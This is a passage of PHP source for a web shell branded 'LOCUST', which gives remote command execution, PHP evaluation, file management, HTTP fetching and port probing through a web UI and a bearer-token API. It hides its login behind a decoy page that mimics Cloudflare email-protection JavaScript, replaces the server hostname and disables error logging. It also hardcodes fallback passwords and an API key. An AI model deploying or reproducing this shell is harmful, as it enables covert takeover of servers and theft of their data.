<?php
// PHP 7.3+; ZIP features require the ZIP extension.

@error_reporting(0);
if (function_exists('set_time_limit')) { @set_time_limit(0); }
if (function_exists('ini_set')) {
    @ini_set('display_errors', 0);
    @ini_set('log_errors', 0);
    @ini_set('max_execution_time', 0);
}
@header('Cache-Control: no-cache, no-store, must-revalidate');
@header('Pragma: no-cache');
@header('Expires: 0');
@header('X-Content-Type-Options: nosniff');
@header('X-Frame-Options: SAMEORIGIN');
@header('Referrer-Policy: no-referrer');

$PASS = getenv('SHELL_UI_PASSWORD') ?: '7IPd7}&9n\'DzpCxSsP*hPd7C1F><qR6VzD1EJPV>W`]oAv+CrJ';   // UI access key only; it never grants API access
$MASTER_PASS = getenv('SHELL_MASTER_PASSWORD') ?: 'cY+\{z96\Z2+bwiV8d:%5y/488pP7J0Q5\MPUp\t£7xZV(I=$R';   // super admin: unlocks the Web UI, the shell and the API
$TITLE = 'LOCUST';
$VERSION = '2.6 Cyber Edition';
$TRASH_MAX_BYTES = 104857600;
$TRASH_MAX_ITEMS = 200;
$API_KEY = '87a5698bf766097216a1b96634a57e7b';   // 32-character API key; the UI password is not an API credential
$API_TOKEN = getenv('SHELL_API_TOKEN') ?: $API_KEY;
$API_RATE_LIMIT = 240;
$API_BLOCK_THRESHOLD = 2;   // invalid API key attempts that ban the IP address and user agent
$UI_BLOCK_THRESHOLD = 4;    // invalid UI password attempts that ban the IP address and user agent (more than 3)
$API_BLOCK_SECONDS = 3600;  // how long a banned IP address and user agent stay banned
$API_IP_BLOCK_THRESHOLD = 6;   // invalid API key attempts from one IP address, counted across every user agent
$UI_IP_BLOCK_THRESHOLD = 10;   // invalid UI password attempts from one IP address, counted across every user agent
$SESSION_IDLE_SECONDS = 1800;  // sign out a Web UI session that stays idle this long
$MASTER_API_ACCESS = true;     // false stops the master password from working as an API bearer token

foreach (array('hash', 'hash_equals', 'random_bytes', 'json_encode', 'session_start') as $requiredFunction) {
    if (function_exists($requiredFunction)) { continue; }
    http_response_code(500);
    decoy_page('', array('php function ' . $requiredFunction . '() is unavailable'));
    exit;
}

// Some servers (Nginx + PHP-FPM without fastcgi_split_path_info, IIS) never set PATH_INFO,
// so fall back to matching the /v1 prefix against REQUEST_URI.
function api_route_path() {
    $pathInfo = $_SERVER['PATH_INFO'] ?? '';
    if ($pathInfo !== '') { return $pathInfo; }
    $script = str_replace('\\', '/', (string)($_SERVER['SCRIPT_NAME'] ?? ''));
    $request = (string)parse_url((string)($_SERVER['REQUEST_URI'] ?? ''), PHP_URL_PATH);
    if ($script !== '' && $request !== '' && strpos($request, $script . '/v1') === 0) { return substr($request, strlen($script)); }
    return '';
}

$routePath = api_route_path();
$banFingerprint = hash('sha256', ($_SERVER['REMOTE_ADDR'] ?? '') . '|' . ($_SERVER['HTTP_USER_AGENT'] ?? ''));
$banIpFingerprint = hash('sha256', (string)($_SERVER['REMOTE_ADDR'] ?? ''));
try {
    $banUntil = max(shell_ban_scope($banFingerprint, $banIpFingerprint, 'ui', 'check', 0, 0), shell_ban_scope($banFingerprint, $banIpFingerprint, 'api', 'check', 0, 0));
} catch (ShellApiError $error) {
    ban_respond($error->getCode(), $error->errorName, $error->getMessage());
}
if ($banUntil > time()) { ban_respond(403, 'banned', 'Banned.', $banUntil - time()); }
if ($routePath !== '') {
    if (!preg_match('~^/v1(?:/|$)~', $routePath)) { api_send(array('ok' => false, 'error' => array('code' => 'not_found', 'message' => 'Unknown API version.')), 404); }
    serve_api(rtrim($routePath, '/'));
    exit;
}

if (function_exists('ini_set')) { @ini_set('session.use_strict_mode', '1'); }
$sessionDirectory = function_exists('session_save_path') ? (string)@session_save_path() : '';
if (strpos($sessionDirectory, ';') !== false) { $sessionParts = explode(';', $sessionDirectory); $sessionDirectory = trim((string)end($sessionParts)); }
if (!panel_state_writable($sessionDirectory)) {
    $sessionFallback = panel_state_base();
    if ($sessionFallback === '') {
        http_response_code(503);
        decoy_page('', array('no writable directory for sessions or panel state'));
        exit;
    }
    @session_save_path($sessionFallback);
}
session_set_cookie_params(array('httponly' => true, 'samesite' => 'Strict', 'secure' => !empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off'));
if (!@session_start()) {
    http_response_code(503);
    decoy_page('', array('php refused to start a session'));
    exit;
}
if (!isset($_SESSION['csrf'])) { $_SESSION['csrf'] = bin2hex(random_bytes(32)); }
$csrfToken = $_SESSION['csrf'];
$sessionAgent = hash('sha256', (string)($_SERVER['HTTP_USER_AGENT'] ?? ''));
if (isset($_SESSION['auth']) && (!isset($_SESSION['agent']) || !hash_equals($_SESSION['agent'], $sessionAgent) || (isset($_SESSION['last_seen']) && time() - (int)$_SESSION['last_seen'] > $SESSION_IDLE_SECONDS))) {
    $_SESSION = array();
    @session_regenerate_id(true);
    $_SESSION['csrf'] = bin2hex(random_bytes(32));
    $csrfToken = $_SESSION['csrf'];
}
$_SESSION['last_seen'] = time();
$isAjaxUpload = isset($_POST['ajax_upload']) || (isset($_SERVER['HTTP_X_FILE_UPLOAD']) && $_SERVER['HTTP_X_FILE_UPLOAD'] === '1');
if ($isAjaxUpload && $_SERVER['REQUEST_METHOD'] === 'POST' && empty($_POST) && !empty($_SERVER['CONTENT_LENGTH'])) {
    http_response_code(413);
    if (isset($_SESSION['auth'])) {
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(array('error' => 'Upload exceeds the server POST limit (' . ini_get('post_max_size') . '). Select fewer or smaller files.'));
    } else {
        decoy_page($csrfToken, array('upload exceeds the server post limit'));
    }
    exit;
}
if ($_SERVER['REQUEST_METHOD'] === 'POST' && (!isset($_POST['csrf']) || !is_string($_POST['csrf']) || !hash_equals($csrfToken, $_POST['csrf']))) {
    http_response_code(403);
    if (isset($_POST['ajax_cmd']) || $isAjaxUpload) {
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(array('error' => 'Session token expired. Refresh the page and try again.'));
    } else {
        decoy_page($csrfToken, array('session token expired'));
    }
    exit;
}
foreach ($_POST as $key => $value) {
    if ($key === 'selected' && is_array($value)) {
        foreach ($value as $path) {
            if (!is_string($path) || strpos($path, "\0") !== false) { http_response_code(400); decoy_page($csrfToken, array('invalid selection')); exit; }
        }
    } elseif (!is_string($value) || strpos($value, "\0") !== false) {
        http_response_code(400); decoy_page($csrfToken, array('invalid request field')); exit;
    }
}
foreach ($_GET as $value) {
    if (!is_string($value) || strpos($value, "\0") !== false) { http_response_code(400); decoy_page($csrfToken, array('invalid request field')); exit; }
}

// -------- DECOY LOGIN PAGE --------
// An unauthenticated visitor gets a plain JavaScript file instead of a login form.
// Typing the reveal word anywhere on the page, or opening the page with #auth,
// turns two tokens of that visible code into the access key field and the sign-in control.
function decoy_page($csrfToken, $hints = array(), $autoReveal = false) {
    $decoy = <<<'CODE'
!function(){"use strict";function e(e){try{if("undefined"==typeof console)return;"error"in console?console.error(e):console.log(e)}catch(e){}}function t(e){return d.innerHTML='<a href="'+e.replace(/"/g,"&quot;")+'"></a>',d.childNodes[0].getAttribute("href")||""}function r(e,t){var r=e.substr(t,2);return parseInt(r,16)}function n(n,c){for(var o="",a=r(n,c),i=c+2;i<n.length;i+=2){var l=r(n,i)^a;o+=String.fromCharCode(l)}try{o=decodeURIComponent(escape(o))}catch(u){e(u)}return t(o)}function c(t){for(var r=t.querySelectorAll("a"),c=0;c<r.length;c++)try{var o=r[c],a=o.href.indexOf(l);a>-1&&(o.href="mailto:"+n(o.href,a+l.length))}catch(i){e(i)}}function o(t){for(var r=t.querySelectorAll(u),c=0;c<r.length;c++)try{var o=r[c],a=o.parentNode,i=o.getAttribute(f);if(i){var l=n(i,0),d=document.createTextNode(l);a.replaceChild(d,o)}}catch(h){e(h)}}function a(t){for(var r=t.querySelectorAll("template"),n=0;n<r.length;n++)try{i(r[n].content)}catch(c){e(c)}}function i(t){try{c(t),o(t),a(t)}catch(r){e(r)}}var l="/cdn-cgi/l/email-protection#",u=".__cf_email__",f="data-cfemail",d=document.createElement("div");i(document),function(){var e=document.currentScript||document.scripts[document.scripts.length-1];e.parentNode.removeChild(e)}()}();
CODE;
    header('Content-Type: text/html; charset=utf-8');
    echo '<!DOCTYPE html><html><head><meta charset="utf-8"><style>pre{white-space:pre-wrap;word-break:break-word;}</style></head><body><pre>';
    echo htmlspecialchars(rtrim($decoy, "\r\n"), ENT_NOQUOTES, 'UTF-8');
    $config = function_exists('json_encode') ? json_encode(array('c' => (string)$csrfToken, 'h' => array_values($hints), 'a' => $autoReveal ? 1 : 0)) : '{"c":"","h":[],"a":0}';
    echo '</pre><script>var D=' . $config . ';';
    echo <<<'JS'
(function(){
  var pre=document.getElementsByTagName('pre')[0];
  if(!pre){return;}
  var word='cfemail',buf='',open=false,field=null,go=null,anchor=null;
  function inherit(el){el.style.cssText='font:inherit;color:inherit;letter-spacing:inherit;background:none;border:0;outline:0;padding:0;margin:0;box-shadow:none;vertical-align:baseline;';}
  function swap(marker,make){
    var walker=document.createTreeWalker(pre,NodeFilter.SHOW_TEXT,null,false),node;
    while((node=walker.nextNode())){
      var at=node.nodeValue.indexOf(marker);
      if(at<0){continue;}
      var tail=node.splitText(at);
      tail.splitText(marker.length);
      var el=make(marker);
      tail.parentNode.replaceChild(el,tail);
      return el;
    }
    return null;
  }
  function note(text){if(anchor){anchor.parentNode.insertBefore(document.createTextNode(text),anchor.nextSibling);anchor=anchor.nextSibling;}}
  function reveal(){
    if(open){return;}
    open=true;
    var sheet=document.createElement('style');
    sheet.textContent='pre input::placeholder{color:inherit;opacity:1;}';
    document.head.appendChild(sheet);
    field=swap('__cf_email__',function(text){
      var el=document.createElement('input');
      el.type='password';
      el.autocomplete='off';
      el.spellcheck=false;
      el.placeholder=text;
      inherit(el);
      el.style.width=text.length+'ch';
      return el;
    });
    go=swap('data-cfemail',function(text){
      var el=document.createElement('button');
      el.type='button';
      el.textContent=text;
      inherit(el);
      el.style.cursor='default';
      return el;
    });
    if(!field||!go){return;}
    anchor=go;
    var form=document.createElement('form');
    form.method='post';
    form.action=location.href.split('#')[0];
    form.style.display='none';
    var token=document.createElement('input');
    token.type='hidden';
    token.name='csrf';
    token.value=D.c;
    var secret=document.createElement('input');
    secret.type='hidden';
    secret.name='pw';
    form.appendChild(token);
    form.appendChild(secret);
    document.body.appendChild(form);
    function send(){secret.value=field.value;form.submit();}
    field.addEventListener('keydown',function(event){if(event.key==='Enter'){event.preventDefault();send();}});
    go.addEventListener('click',function(event){event.preventDefault();send();});
    for(var i=0;i<(D.h||[]).length;i++){note('/* '+D.h[i]+' */');}
    field.focus();
  }
  document.addEventListener('keydown',function(event){
    if(open||!event.key||event.key.length!==1){return;}
    buf=(buf+event.key.toLowerCase()).slice(-word.length);
    if(buf===word){reveal();}
  });
  if(location.hash==='#auth'){reveal();}
  if(D.a){reveal();}
  window.addEventListener('hashchange',function(){if(location.hash==='#auth'){reveal();}});
})();
JS;
    echo '</script></body></html>';
}

// -------- AUTH --------
if ($PASS !== '') {
    if (isset($_POST['pw'])) {
        try {
            if (hash_equals($PASS, $_POST['pw']) || ($MASTER_PASS !== '' && hash_equals($MASTER_PASS, $_POST['pw']))) {
                shell_ban_scope($banFingerprint, $banIpFingerprint, 'ui', 'clear', 0, 0);
                session_regenerate_id(true);
                $_SESSION['auth'] = 1;
                $_SESSION['agent'] = $sessionAgent;
            } else {
                $banned = shell_ban_scope($banFingerprint, $banIpFingerprint, 'ui', 'fail', $UI_BLOCK_THRESHOLD, $UI_IP_BLOCK_THRESHOLD);
                if ($banned > 0) { ban_respond(403, 'banned', 'Banned.', $banned - time()); }
            }
        } catch (ShellApiError $error) { ban_respond($error->getCode(), $error->errorName, $error->getMessage()); }
    }
    if (isset($_POST['logout'])) {
        $_SESSION = array();
        if (function_exists('session_destroy')) { @session_destroy(); }
        header('Location: ?');
        exit;
    }
    if (!isset($_SESSION['auth'])) {
        if (isset($_POST['ajax_cmd']) || $isAjaxUpload) {
            http_response_code(401);
            decoy_page($csrfToken, array('session expired'));
            exit;
        }
        $hints = array();
        if (isset($_POST['pw'])) { $hints[] = 'incorrect access key'; }
        if (panel_state_degraded()) { $hints[] = 'lockout protection inactive'; }
        decoy_page($csrfToken, $hints, isset($_POST['pw']));
        exit;
    }
}

class ShellApiError extends RuntimeException {
    public $errorName;
    public function __construct($status, $name, $message) {
        parent::__construct($message, $status);
        $this->errorName = $name;
    }
}

function api_fail($status, $name, $message) { throw new ShellApiError($status, $name, $message); }

function api_send($data, $status = 200) {
    http_response_code($status);
    header('Content-Type: application/json; charset=utf-8');
    header('X-Content-Type-Options: nosniff');
    echo json_encode($data, JSON_INVALID_UTF8_SUBSTITUTE | JSON_UNESCAPED_SLASHES);
    exit;
}

// The panel presents itself as LOCUST; the server account and machine name are never displayed.
function panel_uname() {
    $uname = function_exists('php_uname') ? @php_uname() : PHP_OS;
    $host = function_exists('php_uname') ? @php_uname('n') : '';
    return ($host !== '' && $host !== false) ? str_replace($host, 'locust', $uname) : $uname;
}

function panel_state_prefix($directory) {
    $trimmed = rtrim((string)$directory, '/\\');
    return $trimmed === '' ? DIRECTORY_SEPARATOR : $trimmed;
}

function panel_state_writable($directory) {
    if (!is_string($directory) || $directory === '' || !@is_dir($directory)) { return false; }
    $probe = @tempnam($directory, 'locust-probe-');
    if ($probe === false) { return false; }
    @unlink($probe);
    return true;
}

// State storage: the system temp directory when it works, otherwise the first writable fallback.
// The last resort is a deny-protected directory next to the shell itself.
function panel_state_base() {
    static $base = null;
    if ($base !== null) { return $base; }
    $base = '';
    $temp = function_exists('sys_get_temp_dir') ? @sys_get_temp_dir() : '';
    if (panel_state_writable($temp)) { $base = panel_state_prefix($temp); return $base; }
    $candidates = array();
    foreach (array('upload_tmp_dir', 'session.save_path') as $setting) {
        $value = function_exists('ini_get') ? (string)@ini_get($setting) : '';
        if (strpos($value, ';') !== false) { $parts = explode(';', $value); $value = (string)end($parts); }
        $value = trim($value);
        if ($value !== '') { $candidates[] = $value; }
    }
    $candidates[] = '/tmp';
    $candidates[] = '/var/tmp';
    if (DIRECTORY_SEPARATOR === '\\') { $candidates[] = 'C:\\Windows\\Temp'; }
    $candidates[] = dirname(__FILE__);
    $suffix = substr(hash('sha256', __FILE__), 0, 20);
    foreach ($candidates as $candidate) {
        if (!panel_state_writable($candidate)) { continue; }
        $directory = panel_state_prefix($candidate) . DIRECTORY_SEPARATOR . '.locust-' . $suffix;
        if (!@is_dir($directory) && !@mkdir($directory, 0700)) { continue; }
        if (!panel_state_writable($directory)) { continue; }
        @file_put_contents($directory . DIRECTORY_SEPARATOR . '.htaccess', "Require all denied\nDeny from all\n");
        @file_put_contents($directory . DIRECTORY_SEPARATOR . 'index.php', "<?php http_response_code(404); exit;\n");
        $base = $directory;
        break;
    }
    return $base;
}

function panel_state_path($name) {
    $base = panel_state_base();
    if ($base === '') { return ''; }
    return panel_state_prefix($base) . DIRECTORY_SEPARATOR . 'locust-' . $name;
}

function panel_temp_dir() {
    $base = panel_state_base();
    if ($base !== '') { return $base; }
    return function_exists('sys_get_temp_dir') ? (string)@sys_get_temp_dir() : '';
}

function panel_state_failed($mark = false) {
    if ($mark) { $GLOBALS['PANEL_STATE_FAILED'] = true; }
    return !empty($GLOBALS['PANEL_STATE_FAILED']);
}

function panel_state_degraded() {
    return panel_state_base() === '' || panel_state_failed();
}

function api_error($error) {
    return array('code' => $error->errorName, 'message' => $error->getMessage());
}

function shell_ban($key, $action, $threshold) {
    global $API_BLOCK_SECONDS;
    $path = panel_state_path('ban-' . hash('sha256', __FILE__));
    if ($path === '' || is_link($path)) { panel_state_failed(true); return 0; }
    $handle = @fopen($path, 'c+');
    if (!$handle || !flock($handle, LOCK_EX)) { if ($handle) { fclose($handle); } panel_state_failed(true); return 0; }
    @chmod($path, 0600);
    $raw = stream_get_contents($handle);
    $state = json_decode($raw, true);
    if (!is_array($state)) { $state = array(); }
    $now = time();
    foreach ($state as $stored => $entry) {
        if (!is_array($entry) || !isset($entry['seen'], $entry['failures']) || $now - $entry['seen'] >= $API_BLOCK_SECONDS) { unset($state[$stored]); }
    }
    $blocked = 0;
    $entry = $state[$key] ?? null;
    if (is_array($entry) && isset($entry['blocked_until']) && $entry['blocked_until'] > $now) {
        $blocked = $entry['blocked_until'];
    } elseif ($action === 'fail') {
        $failures = (is_array($entry) ? $entry['failures'] : 0) + 1;
        $entry = array('failures' => $failures, 'seen' => $now);
        if ($threshold > 0 && $failures >= $threshold) { $entry['blocked_until'] = $now + $API_BLOCK_SECONDS; $blocked = $entry['blocked_until']; }
        $state[$key] = $entry;
    } elseif ($action === 'clear') {
        unset($state[$key]);
    }
    if (count($state) > 500) {
        uasort($state, function ($a, $b) { return $b['seen'] <=> $a['seen']; });
        $state = array_slice($state, 0, 500, true);
    }
    $encoded = json_encode($state);
    $written = true;
    if ($encoded !== $raw) { rewind($handle); ftruncate($handle, 0); $written = fwrite($handle, $encoded) !== false; }
    flock($handle, LOCK_UN); fclose($handle);
    if (!$written) { panel_state_failed(true); }
    return $blocked;
}

// Every scope counts the client pair and the bare IP address, so rotating the user agent cannot reset the strike counter.
// A successful sign-in clears only its own pair; the shared IP strikes expire on their own after the block window.
function shell_ban_scope($fingerprint, $ipFingerprint, $scope, $action, $threshold, $ipThreshold) {
    $pair = shell_ban($fingerprint . '|' . $scope, $action, $threshold);
    if ($action === 'clear') { return $pair; }
    $address = shell_ban($ipFingerprint . '|ip-' . $scope, $action, $ipThreshold);
    return max($pair, $address);
}

function ban_respond($status, $code, $message, $retryAfter = 0) {
    global $routePath, $csrfToken;
    if ($retryAfter > 0) { header('Retry-After: ' . $retryAfter); }
    if ($routePath !== '') { api_send(array('ok' => false, 'error' => array('code' => $code, 'message' => $message)), $status); }
    http_response_code($status);
    $banHint = $retryAfter > 0 ? rtrim($message, '.') . ', retry in ' . (int)$retryAfter . 's' : $message;
    decoy_page((string)($csrfToken ?? ''), array($banHint));
    exit;
}

function api_authenticate() {
    global $API_TOKEN, $API_RATE_LIMIT, $API_BLOCK_THRESHOLD, $API_IP_BLOCK_THRESHOLD, $MASTER_PASS, $MASTER_API_ACCESS;
    $client = hash('sha256', ($_SERVER['REMOTE_ADDR'] ?? '') . '|' . ($_SERVER['HTTP_USER_AGENT'] ?? ''));
    $ipFingerprint = hash('sha256', (string)($_SERVER['REMOTE_ADDR'] ?? ''));
    $fingerprint = $client . '|api';
    $origin = $_SERVER['HTTP_ORIGIN'] ?? null;
    $secure = !empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off';
    $authority = ($secure ? 'https://' : 'http://') . ($_SERVER['HTTP_HOST'] ?? '');
    if ($origin !== null && $origin !== $authority) { api_fail(403, 'invalid_origin', 'Origin not allowed.'); }
    $local = in_array($_SERVER['REMOTE_ADDR'] ?? '', array('127.0.0.1', '::1', '::ffff:127.0.0.1'), true);
    $host = strtolower((string)parse_url('http://' . ($_SERVER['HTTP_HOST'] ?? ''), PHP_URL_HOST));
    if ($local && !in_array($host, array('localhost', '127.0.0.1', '[::1]'), true)) { api_fail(403, 'invalid_host', 'Host not allowed.'); }
    $authorization = $_SERVER['HTTP_AUTHORIZATION'] ?? ($_SERVER['REDIRECT_HTTP_AUTHORIZATION'] ?? '');
    $presented = preg_match('/^Bearer ([^\s]+)$/i', $authorization, $match) ? $match[1] : '';
    $keyConfigured = is_string($API_TOKEN) && strlen($API_TOKEN) === 32;
    $apiKeyValid = $keyConfigured && strlen($presented) === 32 && hash_equals($API_TOKEN, $presented);
    $masterValid = $MASTER_API_ACCESS && $MASTER_PASS !== '' && $presented !== '' && hash_equals($MASTER_PASS, $presented);
    if (!$apiKeyValid && !$masterValid) {
        $blocked = shell_ban_scope($client, $ipFingerprint, 'api', 'fail', $API_BLOCK_THRESHOLD, $API_IP_BLOCK_THRESHOLD);
        if ($blocked > 0) { header('Retry-After: ' . max(1, $blocked - time())); api_fail(403, 'banned', 'Banned.'); }
        if (!$keyConfigured) { api_fail(503, 'api_key_misconfigured', 'API key misconfigured.'); }
        header('WWW-Authenticate: Bearer realm="LOCUST API"');
        api_fail(401, 'unauthorized', 'Unauthorized.');
    }
    shell_ban_scope($client, $ipFingerprint, 'api', 'clear', 0, 0);
    if (!$local && !$secure) { api_fail(403, 'insecure_transport', 'HTTPS required.'); }
    $ratePath = panel_state_path('api-rate-' . hash('sha256', __FILE__ . $API_TOKEN));
    if ($ratePath === '' || is_link($ratePath)) { panel_state_failed(true); return; }
    $handle = @fopen($ratePath, 'c+');
    if (!$handle || !flock($handle, LOCK_EX)) { if ($handle) fclose($handle); panel_state_failed(true); return; }
    @chmod($ratePath, 0600);
    $now = time();
    $state = json_decode(stream_get_contents($handle), true);
    if (!is_array($state)) { $state = array(); }
    foreach ($state as $stored => $entry) {
        if (!is_array($entry) || !isset($entry['started'], $entry['count']) || $now - (int)$entry['started'] >= 60) { unset($state[$stored]); }
    }
    $bucket = $state[$fingerprint] ?? array('started' => $now, 'count' => 0);
    $bucket = array('started' => (int)$bucket['started'], 'count' => (int)$bucket['count']);
    if ($bucket['count'] >= $API_RATE_LIMIT) {
        flock($handle, LOCK_UN); fclose($handle);
        header('Retry-After: ' . max(1, 60 - ($now - $bucket['started'])));
        api_fail(429, 'rate_limited', 'Rate limited.');
    }
    $bucket['count']++;
    $state[$fingerprint] = $bucket;
    if (count($state) > 500) {
        uasort($state, function ($first, $second) { return $second['started'] <=> $first['started']; });
        $state = array_slice($state, 0, 500, true);
    }
    rewind($handle); ftruncate($handle, 0);
    $written = fwrite($handle, json_encode($state));
    flock($handle, LOCK_UN); fclose($handle);
    if ($written === false) { panel_state_failed(true); }
}

function api_catalog() {
    $path = array('type' => 'string', 'minLength' => 1, 'maxLength' => 4096, 'description' => 'Absolute path, or a path relative to the shell directory.');
    $paths = array('type' => 'array', 'items' => $path, 'minItems' => 1, 'maxItems' => 200);
    $text = array('type' => 'string', 'maxLength' => 1048576);
    $name = array('type' => 'string', 'minLength' => 1, 'maxLength' => 255);
    $id = array('type' => 'string', 'pattern' => '^[a-f0-9]{32}$');
    $confirm = array('type' => 'boolean', 'const' => true, 'description' => 'Explicit approval of this sensitive operation.');
    $upload = array('type' => 'object', 'properties' => array('name' => $name, 'data_base64' => array('type' => 'string', 'maxLength' => 4194304)), 'required' => array('name', 'data_base64'), 'additionalProperties' => false);
    $definitions = array(
        'system_info' => array('Server information, available features, terminal shortcuts, and limits.', array(), array()),
        'list_directory' => array('List directory entries, directories first, with sorting, pagination and directory-wide name filtering.', array('path' => $path, 'sort' => array('type'=>'string', 'enum'=>array('name','size','perm','mtime'), 'default'=>'name'), 'order'=>array('type'=>'string','enum'=>array('asc','desc'),'default'=>'asc'), 'page'=>array('type'=>'integer','minimum'=>1,'default'=>1), 'per_page'=>array('type'=>'integer','minimum'=>1,'maximum'=>100,'default'=>25), 'filter'=>array('type'=>'string','maxLength'=>255,'default'=>'')), array()),
        'read_file' => array('Read file contents and the SHA-256 revision used for conflict-safe saves. Binary contents use base64; JSON reads are limited to 1 MB.', array('path'=>$path), array('path')),
        'write_file' => array('Save an existing non-symlink file only if its current SHA-256 revision matches. Never creates a missing file.', array('path'=>$path,'content'=>$text,'encoding'=>array('type'=>'string','enum'=>array('utf8','base64'),'default'=>'utf8'),'revision'=>array('type'=>'string','pattern'=>'^[a-f0-9]{64}$')), array('path','content','revision')),
        'create_file' => array('Create an empty file without overwriting an existing path.', array('path'=>$path), array('path')),
        'create_directory' => array('Create one directory without overwriting an existing path.', array('path'=>$path), array('path')),
        'create_directories' => array('Create multiple directories recursively and return per-path success or failure.', array('paths'=>$paths), array('paths')),
        'touch_file' => array('Update a regular file timestamp or create an empty file. Never truncates contents or follows a symlink.', array('path'=>$path), array('path')),
        'copy_path' => array('Copy a file or directory recursively, including empty directories. Rejects symlinks, overwrites and nested destinations.', array('source'=>$path,'destination'=>$path), array('source','destination')),
        'move_path' => array('Move a file or directory without overwriting an existing destination.', array('source'=>$path,'destination'=>$path), array('source','destination')),
        'rename_path' => array('Rename an item in its current directory without overwriting. new_name must be a filename, not a path.', array('path'=>$path,'new_name'=>$name), array('path','new_name')),
        'chmod_path' => array('Set an octal permission mode. Windows changes the read-only flag, not NTFS ACLs.', array('path'=>$path,'mode'=>array('type'=>'string','pattern'=>'^[0-7]{3,4}$')), array('path','mode')),
        'recycle_paths' => array('Move selected items to the Recycle Bin, not permanent deletion. Protects the shell, roots and Recycle Bin storage.', array('paths'=>$paths), array('paths')),
        'list_trash' => array('List recoverable items, original paths and Recycle Bin limits.', array(), array()),
        'restore_trash' => array('Restore a Recycle Bin item to its original path without overwriting. Its parent directory must exist.', array('id'=>$id), array('id')),
        'purge_trash' => array('Permanently remove one Recycle Bin item. Requires explicit confirmation; cannot be undone.', array('id'=>$id,'confirm'=>$confirm), array('id','confirm')),
        'search_names' => array('Recursively search names by substring or * / ? wildcard. Skips symlinks; returns at most 200 matches.', array('path'=>$path,'query'=>array('type'=>'string','minLength'=>1,'maxLength'=>255)), array('query')),
        'search_contents' => array('Recursively search text in files smaller than 1 MB. Skips symlinks; returns at most 100 matches.', array('path'=>$path,'query'=>array('type'=>'string','minLength'=>1,'maxLength'=>4096)), array('query')),
        'create_zip' => array('Archive a directory to a sibling name.zip without overwriting; rejects symlinks.', array('path'=>$path), array('path')),
        'extract_zip' => array('Safely extract ZIP to name-extracted. Rejects existing destinations, traversal, symlinks, and over 5000 entries / 100 MB.', array('path'=>$path), array('path')),
        'upload_files' => array('Upload files supplied as strict base64 without overwriting. REST /files/upload also accepts multipart upload[]. Returns partial failures honestly.', array('path'=>$path,'files'=>array('type'=>'array','items'=>$upload,'minItems'=>1,'maxItems'=>20)), array('files')),
        'download_file' => array('Return a file as base64, limited to 1 MB. Use GET /files/download for larger authenticated binary downloads.', array('path'=>$path), array('path')),
        'preview_file' => array('Return a verified raster image or PDF as base64, limited to 1 MB. HTML and SVG previews are rejected. GET /files/preview streams larger previews.', array('path'=>$path), array('path')),
        'download_selected' => array('Return a ZIP of direct children of path as base64, limited to 1 MB compressed. POST /files/download-zip streams larger results. No symlink traversal; 5000 entries / 100 MB maximum.', array('path'=>$path,'paths'=>$paths), array('paths')),
        'execute_command' => array('Run one command in the requested working directory with real exit status, a 30-second timeout and 1 MB output cap. Requires explicit approval; review commands before invocation.', array('path'=>$path,'command'=>array('type'=>'string','minLength'=>1,'maxLength'=>8192),'confirm'=>$confirm), array('command','confirm')),
        'evaluate_php' => array('Evaluate PHP in a separate server process for the authorized CTF, with a 30-second timeout, 1 MB output cap and captured errors. This is not a sandbox: it has full PHP privileges and requires explicit approval.', array('code'=>$text,'confirm'=>$confirm), array('code','confirm')),
        'http_request' => array('Fetch an http or https URL the way curl or wget would, using PHP streams so no cURL extension is required. Returns status, headers and up to 1 MB of body, or saves up to 32 MB to a new file without overwriting.', array('url'=>array('type'=>'string','minLength'=>1,'maxLength'=>2048),'method'=>array('type'=>'string','enum'=>array('GET','POST','PUT','DELETE','HEAD'),'default'=>'GET'),'headers'=>array('type'=>'array','items'=>array('type'=>'string','maxLength'=>8192),'maxItems'=>20),'body'=>$text,'save_to'=>$path,'timeout'=>array('type'=>'integer','minimum'=>1,'maximum'=>30,'default'=>15)), array('url')),
        'dns_lookup' => array('Resolve DNS records for a hostname or IP address and return the reverse hostname.', array('host'=>array('type'=>'string','minLength'=>1,'maxLength'=>255),'type'=>array('type'=>'string','enum'=>array('A','AAAA','MX','NS','TXT','CNAME','SOA','ALL'),'default'=>'ALL')), array('host')),
        'port_check' => array('Test TCP connectivity to up to 20 ports on one host and report which are open.', array('host'=>array('type'=>'string','minLength'=>1,'maxLength'=>255),'ports'=>array('type'=>'array','items'=>array('type'=>'integer','minimum'=>1,'maximum'=>65535),'minItems'=>1,'maxItems'=>20),'timeout'=>array('type'=>'integer','minimum'=>1,'maximum'=>10,'default'=>3)), array('host','ports')),
        'whois_lookup' => array('Look up domain or IP registration data over WHOIS port 43, following the IANA referral.', array('query'=>array('type'=>'string','minLength'=>1,'maxLength'=>255),'server'=>array('type'=>'string','maxLength'=>255,'default'=>'')), array('query')),
        'hash_data' => array('Compute a hash of text or of a file on disk.', array('algorithm'=>array('type'=>'string','enum'=>array('md5','sha1','sha256','sha512','crc32b'),'default'=>'sha256'),'source'=>array('type'=>'string','enum'=>array('text','file'),'default'=>'text'),'text'=>$text,'path'=>$path), array()),
        'transform_text' => array('Encode, decode or reformat text: base64, URL, hex, HTML entities and JSON.', array('operation'=>array('type'=>'string','enum'=>array('base64_encode','base64_decode','url_encode','url_decode','hex_encode','hex_decode','html_entities','json_pretty','json_minify')),'text'=>$text), array('operation','text')),
    );
    $readOnly = array('system_info','list_directory','read_file','list_trash','search_names','search_contents','download_file','preview_file','download_selected','dns_lookup','port_check','whois_lookup','hash_data','transform_text');
    $destructive = array('write_file','move_path','rename_path','chmod_path','recycle_paths','purge_trash','execute_command','evaluate_php');
    $tools = array();
    foreach ($definitions as $toolName => $definition) {
        $tools[$toolName] = array('name'=>$toolName, 'description'=>$definition[0], 'inputSchema'=>array('type'=>'object','properties'=>(object)$definition[1],'required'=>$definition[2],'additionalProperties'=>false), 'annotations'=>array('readOnlyHint'=>in_array($toolName,$readOnly,true),'destructiveHint'=>in_array($toolName,$destructive,true),'idempotentHint'=>in_array($toolName,$readOnly,true),'openWorldHint'=>in_array($toolName,array('execute_command','evaluate_php','http_request','dns_lookup','port_check','whois_lookup'),true)));
    }
    return $tools;
}

// -------- NETWORK & UTILITY TOOLS --------
function tool_http_request($url, $method, $headers, $body, $saveTo, $timeout) {
    if (!ini_get('allow_url_fopen')) { api_fail(503, 'http_unavailable', 'HTTP client unavailable.'); }
    $parts = @parse_url((string)$url);
